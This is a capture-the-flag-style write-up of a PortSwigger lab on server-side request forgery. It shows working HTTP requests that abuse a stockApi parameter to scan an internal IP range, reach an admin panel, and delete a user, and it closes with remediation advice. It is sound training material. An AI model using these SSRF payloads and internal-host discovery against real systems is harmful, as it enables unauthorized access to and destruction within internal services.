# Lab: Basic SSRF Against Another Back-End System

**Platform:** PortSwigger Web Security Academy  
**Difficulty:** Apprentice  
**Vulnerability:** Server-Side Request Forgery (SSRF)  
**Status:** Solved

## 1. Vulnerability Overview

Server-Side Request Forgery (SSRF) is a vulnerability that allows an attacker to manipulate a server into sending HTTP requests to unintended destinations.

These destinations may include internal services, private network hosts, administrative interfaces, or other resources that are not directly accessible from the internet.

In this lab, the application provided a stock-check functionality that fetched information from an internal backend system.

The `stockApi` parameter was vulnerable because it accepted a user-controlled URL without properly restricting the destination.

**Lab Objective:**

- Discover an internal administrative interface on the `192.168.0.X` network.
- Identify the service running on port `8080`.
- Access the internal admin interface through SSRF.
- Delete the user `carlos`.

## 2. Source & Sink Identification

### Source

The vulnerable input was the `stockApi` parameter in the stock-check request.

**Endpoint:**

```http
POST /product/stock HTTP/1.1
```

**Original parameter:**

```text
stockApi=http://192.168.0.1:8080/product/stock/check?productId=2&storeId=1
```

The application accepted a URL through this parameter and used it to retrieve stock information.

### Sink

The server-side URL-fetching functionality that processed the `stockApi` value acted as the SSRF sink.

The application sent requests to the URL supplied through the parameter and returned the fetched response.

This allowed the destination to be changed from the intended stock-check service to other internal hosts and endpoints.

## 3. Vulnerable Code Analysis

The application trusted a user-controlled URL when performing server-side HTTP requests.

Conceptually, the vulnerable implementation behaved like:

```python
def check_stock(stock_api):
    response = server_http_request(stock_api)
    return response.body
```

This is a simplified representation, not the application's actual source code.

The security problem was the absence of proper destination validation and restrictions.

An attacker could potentially change the destination to:

- Internal IP addresses.
- Internal administrative interfaces.
- Other backend services.
- Sensitive internal resources.

As a result, the application could be abused as a bridge between an external attacker and internal infrastructure.

## 4. Investigation and Exploitation

### Step 1: Identify the SSRF Injection Point

First, I opened a product page and used the stock-check functionality.

I intercepted the request using Caido.

**Request:**

```http
POST /product/stock HTTP/1.1
Host: target.web-security-academy.net
Content-Type: application/x-www-form-urlencoded

stockApi=http://192.168.0.1:8080/product/stock/check?productId=2&storeId=1
```

The `stockApi` parameter contained a URL that the backend fetched.

This was the initial indication of a potential SSRF vulnerability.

### Step 2: Test the Internal Service

I examined the original stock-check destination:

```text
http://192.168.0.1:8080/product/stock/check?productId=2&storeId=1
```

The server returned:

```http
HTTP/1.1 200 OK
Content-Type: text/plain; charset=utf-8

102
```

The response contained `102`, representing the returned stock information.

This confirmed that the application could retrieve data from the specified internal service and return its response.

### Step 3: Discover the Internal Administrative Interface

The lab specified that the internal administrative interface was located somewhere within the `192.168.0.X` IP range and was running on port `8080`.

However, the exact IP address was unknown.

I used Caido's automation functionality to identify the host exposing the administrative interface.

Instead of testing only the root path, I included the `/admin` path during the IP discovery process.

**Automation target:**

```text
http://192.168.0.1:8080/admin
```

I configured the automation to change only the last octet of the IP address while keeping the port and `/admin` path unchanged.

**Tested range:**

```text
192.168.0.1:8080/admin
-
192.168.0.254:8080/admin
```

The automation results identified:

```text
http://192.168.0.78:8080/admin
```

This endpoint returned HTTP `200 OK`.

I then inspected the response body and confirmed that it contained the internal administrative interface.

### Step 4: Identify the Administrative Action

After discovering the admin interface, I inspected its returned HTML response.

I found the following link associated with deleting the user `carlos`:

```html
<a href="/http://192.168.0.78:8080/admin/delete?username=carlos">
    Delete
</a>
```

This revealed the internal administrative deletion endpoint.

I extracted the intended absolute URL:

```text
http://192.168.0.78:8080/admin/delete?username=carlos
```

This endpoint was then used as the destination in the vulnerable `stockApi` parameter to perform the administrative action through SSRF.
### Step 5: Exploit the Internal Administrative Functionality

After identifying the deletion endpoint, I modified the `stockApi` parameter again.

**Target URL:**

```text
http://192.168.0.78:8080/admin/delete?username=carlos
```

**Request:**

```http
POST /product/stock HTTP/1.1
Host: target.web-security-academy.net
Content-Type: application/x-www-form-urlencoded

stockApi=http://192.168.0.78:8080/admin/delete?username=carlos
```

The external request was still sent to the application's stock-check endpoint.

However, the backend was instructed to fetch the internal administrative deletion URL.

**Response:**

```http
HTTP/1.1 302 Found
Location: http://192.168.0.78:8080/admin
Content-Length: 0
```

The internal service returned an HTTP `302 Found` response and redirected to the admin page.

A redirect alone does not prove that the deletion succeeded, so I performed an additional verification.

### Step 6: Verify the Exploitation

I accessed the internal admin interface again through the SSRF functionality.

After inspecting the admin panel, I confirmed that the user `carlos` was no longer present.

The lab was successfully solved.

## 5. Proof of Concept (PoC)

The following requests demonstrate the vulnerability and its impact.

**Internal administrative interface discovery:**

```text
stockApi=http://192.168.0.78:8080/admin
```

**Internal administrative action:**

```text
stockApi=http://192.168.0.78:8080/admin/delete?username=carlos
```

**Observed response:**

```http
HTTP/1.1 302 Found
Location: http://192.168.0.78:8080/admin
```

**Final verification:**

The user `carlos` was no longer listed in the internal admin interface.

## 6. Payload Breakdown

| Component | Purpose |
|---|---|
| `stockApi` | Vulnerable URL input parameter |
| `192.168.0.78` | Discovered internal host |
| `8080` | Port hosting the administrative interface |
| `/admin` | Internal administrative interface |
| `/admin/delete` | User deletion endpoint |
| `username=carlos` | Identifies the account targeted by the action |

The important part was changing the destination supplied to the server-side URL-fetching functionality.

Initially, the application fetched stock information. By changing the destination, the same functionality was used to reach an internal administrative service.

## 7. Attack Flow

```text
Attacker
   |
   v
Stock Check Functionality
   |
   v
Identify stockApi parameter
   |
   v
Confirm SSRF behavior
   |
   v
Discover internal IP range
   |
   v
Automate host discovery
   |
   v
Find 192.168.0.78:8080
   |
   v
Access /admin
   |
   v
Identify user deletion endpoint
   |
   v
Fetch /admin/delete?username=carlos
   |
   v
Verify user deletion
   |
   v
Lab Solved
```

## 8. Impact

This lab demonstrated that SSRF can have consequences beyond accessing internal information.

An attacker who can influence server-side requests may be able to interact with internal services that are otherwise inaccessible from the public internet.

Depending on the internal service's functionality and authorization controls, potential impacts include:

- **Sensitive Information Disclosure:** Accessing internal resources, configuration files, or API responses.
- **Unauthorized Administrative Actions:** Abusing exposed internal functionality to modify or delete user accounts.
- **Internal Service Access:** Interacting with backend applications and services.
- **Privilege Escalation:** Potentially reaching privileged functionality through improperly protected internal services.
- **Infrastructure Exposure:** Discovering internal hosts, ports, and available services.

In this lab, the demonstrated impact was unauthorized deletion of the `carlos` user through the internal administrative interface.

## 9. Remediation

### 1. Implement Strict URL Validation

Do not allow arbitrary user-controlled URLs.

Validate destinations against a strict allowlist of trusted hosts and services.

### 2. Restrict Access to Internal Networks

Backend services should not be accessible merely because a request originates from an internal network.

Implement proper network segmentation and firewall restrictions.

### 3. Enforce Authentication and Authorization

Internal administrative interfaces must independently enforce authentication and authorization.

Never rely exclusively on network location or the assumption that internal requests are trusted.

### 4. Block Private and Reserved IP Ranges Where Appropriate

Apply destination filtering for private, loopback, link-local, and other restricted address ranges.

Validation should account for DNS resolution and DNS rebinding risks.

### 5. Use Network-Level Egress Controls

Restrict outbound connections from applications to only the destinations and ports required for normal operation.

### 6. Secure Administrative Actions

Use proper authorization checks for sensitive operations and avoid exposing destructive actions through unprotected GET endpoints.

Use appropriate state-changing methods and CSRF protections where browser-based sessions are involved.

## 10. Key Learning Points

- Identified an SSRF vulnerability through a user-controlled URL parameter.
- Confirmed server-side URL fetching by observing the returned internal stock response.
- Used bounded IP discovery to identify an internal backend host.
- Discovered an administrative interface running on port `8080`.
- Inspected the returned HTML to identify an internal administrative endpoint.
- Used SSRF to interact with an internal administrative function.
- Verified the actual impact instead of relying only on the HTTP response status.

**Most Important Takeaway:**

SSRF is not limited to retrieving internal resources. When an application can reach internal services with sensitive functionality, an SSRF vulnerability may allow an attacker to perform unauthorized actions against those services.
